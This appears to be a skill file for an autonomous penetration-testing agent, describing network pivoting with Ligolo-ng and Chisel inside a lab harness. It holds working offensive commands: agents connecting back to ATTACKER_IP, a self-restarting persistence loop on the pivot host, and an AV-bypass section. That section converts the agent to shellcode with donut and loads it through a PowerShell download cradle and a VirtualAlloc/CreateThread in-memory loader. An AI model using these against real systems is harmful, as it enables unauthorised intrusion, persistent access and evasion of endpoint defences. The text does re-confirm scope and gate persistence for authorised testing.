
# Pivoting — Ligolo-ng (default) & Chisel (fallback)

Re-confirm scope before pivoting into a new segment. In a `ctf` lab a segment waits for the operator and an address the
foothold gave does not: record it as a fact of the foothold's host (`record_map`), then route and scan that address alone
(`<address>/32` for INTERNAL_RANGE below). The host's `addresses` take those of its own interfaces and no other's.

Method order: Ligolo-ng first — its relay runs on the pod (the TUN interface needs `NET_ADMIN` and
`/dev/net/tun`, which the pod has), so every tool reaches the segment without a proxy. Chisel with
proxychains only when the relay cannot run or egress is HTTP-only. When neither binary can be dropped,
use built-in OpenSSH, `netsh interface portproxy`, an existing Plink/socat, or SSH dynamic SOCKS for a
bounded forward. A route entry is not reach: a host counts as reached once a TCP connect to it gets
through.

AD-specific relay/coercion → `ad-methodology` (`skill_ref('ad-methodology', 'relay-lateral-movement')`).
Local escalation on a newly-reached host → `skill_ref('windows-host-methodology', 'windows-privesc')`/`skill_ref('linux-host-methodology', 'linux-privesc')`.

## Ligolo-ng (default)

TUN-interface pivot: TCP, UDP, ICMP all work. Daemon mode (`-daemon`, v0.8+) drops the
console only: the proxy stays in the foreground, so it runs as a pod job, and a
headless proxy starts a tunnel only through autobind (below) or its web API.

The agent runs unprivileged; gvisor translates SYN scans to TCP connect() on the
remote end. Pass `--unprivileged` to nmap for best compatibility.

```bash
# TUN interface setup (optional: on Linux the proxy creates a configured interface when the tunnel starts)
ip tuntap add user root mode tun ligolo
ip link set ligolo up

# config with interface + routes (the proxy adds these routes when the tunnel starts)
cat > /workspace/tmp/ligolo.yaml <<'EOF'
interface:
    ligolo:
        routes:
            - INTERNAL_RANGE
EOF

# proxy in daemon mode, as a job (job_start: it does not background itself), on the relay port booked with
# listener_request("c2"); in Exegol the proxy is on PATH as `ligolo-ng`, not ./proxy
ligolo-ng -daemon -selfcert -laddr 0.0.0.0:<LISTENER_PORT> -config /workspace/tmp/ligolo.yaml

# pivot host — run the agent
./agent -connect ATTACKER_IP:<LISTENER_PORT> -ignore-cert &

# a route added after the tunnel started (the config's routes are already in place)
ip route add INTERNAL_RANGE dev ligolo

# tools run directly — no proxychains
nmap -sT -Pn --open --unprivileged -p445,3389 INTERNAL_TARGET
netexec smb INTERNAL_TARGETS -u user -p pass
```

Other targets may be worked through the tunnel when yours is done: the harness ends the proxy once none is, so tear down
neither the proxy nor its interface and route.

**Autobind — how a daemon proxy starts the tunnel.** Add an `agent:` section to
the config keyed by the agent's id (its MAC address by default) with
`autobind: true` and `interface: ligolo`. The proxy reads its config at start:
on first contact take the id from its `Agent joined. id=…` log line (the job's
output), add the section, restart the proxy job, and the agent reconnecting
(the supervised loop below) starts the tunnel. The web API (`web.enabled: true` in the config,
listening on `-api-laddr`) starts one without a restart.

### Keep the pivot up — supervise the agent, don't hand-restart it

A bare `./agent -connect … &` dies with its parent shell, on reboot, and on any transient network drop.

**Always start the agent under a retry loop** so a drop self-heals:

```bash
# on the pivot host — survives disconnects, parent-shell death, and agent crashes
nohup setsid sh -c 'while :; do \
    ./agent -connect ATTACKER_IP:<LISTENER_PORT> -ignore-cert -retry >/dev/null 2>&1; \
    sleep 5; done' >/dev/null 2>&1 &
```

`-retry` handles a proxy that is briefly away; the surrounding loop handles the
agent process itself exiting. `setsid` + `nohup` detach it from the session that
started it. Where the host has a service manager and the engagement permits a
state change, a `systemd` unit with `Restart=always` (or a Scheduled Task set to
restart on failure, on Windows) is sturdier — but it is a **persistence-shaped
change: gate it** like any other.

**Re-verify forwarded TCP before you trust the pivot.** Ping, a route entry and
a connected agent session alone do not prove that the proxy forwards new TCP
connections. Before a batch of internal work, or after a compaction, re-spawn,
target reboot or multi-minute gap, make one bounded connect to a host and port
already proven open:

```bash
timeout 6 nc -n -z -w 5 KNOWN_LIVE_INTERNAL_IP KNOWN_OPEN_PORT
```

That is Ligolo's form, whose route carries the packet. Through a SOCKS pivot (Chisel, `ssh -D`) put `proxychains4 -q`
before `nc`; through a single forwarded port, connect to its local end.

### Repair a path that went down

A tunnel whose job holds an interface with a route (Ligolo-ng, `ssh -w`) is watched by the harness. When its path is lost
a steer says so, the rows behind it wait, and one row is given a stage that repairs it. In any other session build no
second tunnel: do what needs no path, then hand back.

A SOCKS proxy or a single forwarded port is not watched. When several hosts that answered before fail new TCP connections
through one, report it with `ask_planner`, naming the pivot, the row that started it and the failures observed. One failed
connect alone establishes neither an outage nor a dead end.

In the repair:

1. **See which end failed.** The proxy job's output (`job_tail`) says whether the agent left, `ip route` whether the route
   is gone or reads `linkdown`. Then look at the agent's process on the pivot host, by the access your notes hold.
2. **Agent gone:** start it again under the retry loop above, with the address and the port it had.
3. **Start the proxy afresh whenever its agent was lost**, even if the agent connected again: the old one answers that the
   tunnel is already running and carries nothing. End its job and start it with the same configuration, port and
   interface (`job_kill`, `job_start`; a Chisel server in its tmux session). The agent's retry reconnects it, and autobind
   starts the tunnel. At a prompt instead: `session`, choose the agent, `tunnel_start --tun ligolo`.
4. **Another port** only when the old one cannot be booked again (`listener_request("c2")`): the agent then has to be
   started with it too.
5. **Prove it** with the bounded connect above. If it still fails, say in the hand-back which end fails and how.

**Pre-0.8:** requires driving the proxy's TUI through `tmux send-keys`; upgrade
to 0.8+ daemon mode.

Fall back to Chisel when egress blocks raw TCP but allows HTTP/S.

### In-memory agent (AV bypass on Windows)

Convert the agent to shellcode with donut and run it reflectively — no file
touches disk, avoids signature-based AV without needing a custom loader.

Exegol has the `donut-shellcode` Python package (no CLI binary on PATH), so
use the Python API. Copy the agent .exe locally first — `donut.create()`
can't open files from `/opt/resources/` directly.

```bash
# Exegol: generate shellcode from the ligolo agent binary
python3 -c "
import donut, shutil
shutil.copy('/opt/resources/windows/ligolo-ng/agent.exe', '/workspace/tmp/agent.exe')
sc = donut.create(
    file='/workspace/tmp/agent.exe',
    arch=2,
    format=1,
    params='-connect <C2_IP>:<LISTENER_PORT> -ignore-cert',
    output='/workspace/tmp/agent.bin'
)
print(f'{len(sc)} bytes') if sc else print('FAILED')
"

# host both files on a second port booked with listener_request("http")
cd /workspace/tmp && python3 -m http.server <HTTP_LISTENER_PORT>   # serves: agent.bin + ligolo.ps1
```

```powershell
# target cradle
iex(iwr http://<ATTACKER_IP>:<HTTP_LISTENER_PORT>/ligolo.ps1 -UseBasicParsing)

# ligolo.ps1
$url = "http://<ATTACKER_IP>:<HTTP_LISTENER_PORT>/agent.bin"
$wc = New-Object System.Net.WebClient
$buf = $wc.DownloadData($url)

# pinvoke the three kernel32 calls first (the cradle below needs them defined)
Add-Type @"
using System;
using System.Runtime.InteropServices;
public class Kernel32 {
    [DllImport("kernel32")] public static extern IntPtr VirtualAlloc(IntPtr addr, int size, int allocType, int protect);
    [DllImport("kernel32")] public static extern IntPtr CreateThread(IntPtr attr, int stack, IntPtr start, IntPtr param, int flags, IntPtr threadId);
    [DllImport("kernel32")] public static extern int WaitForSingleObject(IntPtr h, int ms);
}
"@

$size = $buf.Length
[IntPtr]$addr = [Kernel32]::VirtualAlloc([IntPtr]::Zero, $size, 0x3000, 0x40)
[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $addr, $size)
$thandle = [Kernel32]::CreateThread([IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [IntPtr]::Zero)
[Kernel32]::WaitForSingleObject($thandle, 0xFFFFFFFF)
```

## Chisel (fallback)

HTTP-tunneled TCP/SOCKS — fallback when egress is restrictive (HTTP/S only).
Requires proxychains. Chisel server blocks, so it needs tmux.

```bash
tmux new-session -d -s pivot-chisel 'chisel server -p <LISTENER_PORT> --reverse'

# pivot host
./chisel client attacker_ip:<LISTENER_PORT> R:socks &
# proxychains against 127.0.0.1:1080

# forward mode — expose a specific pivot-side port
./chisel client attacker_ip:<LISTENER_PORT> 8080:internal-host:80 &

# tear down
tmux kill-session -t pivot-chisel
```

**A SOCKS tunnel that never closes.** SOCKS has no end-of-connection message, so each implementation must pass
the target's close on itself; chisel before 1.12.0 and revsocks built on `go-socks5` drop it when the target
closes first: the client hangs, `CLOSE_WAIT` sockets pile up, scans and downloads never finish. It looks like a
filtering firewall or a slow target. Test with the exit on the pivot host and OpenBSD netcat on both ends
(`nc.openbsd`; ncat and traditional nc lack these options): there, `echo test | nc.openbsd -N -l -p 10000`; on
the pod, `timeout 10 nc.openbsd -d -X 5 -x 127.0.0.1:1080 127.0.0.1 10000` must print `test` and exit before
the timeout. Fix: chisel 1.12.0 or later on both ends (`chisel --version`), or an SSH SOCKS tunnel (`ssh -D`,
`ssh -R`), which passes the close.

**Windows AV/EDR** — Ligolo-ng agent, chisel client, and WinPEAS are binaries
Defender flags. Prefer in-memory execution → `skill_ref('windows-host-methodology', 'windows-evasion')`.
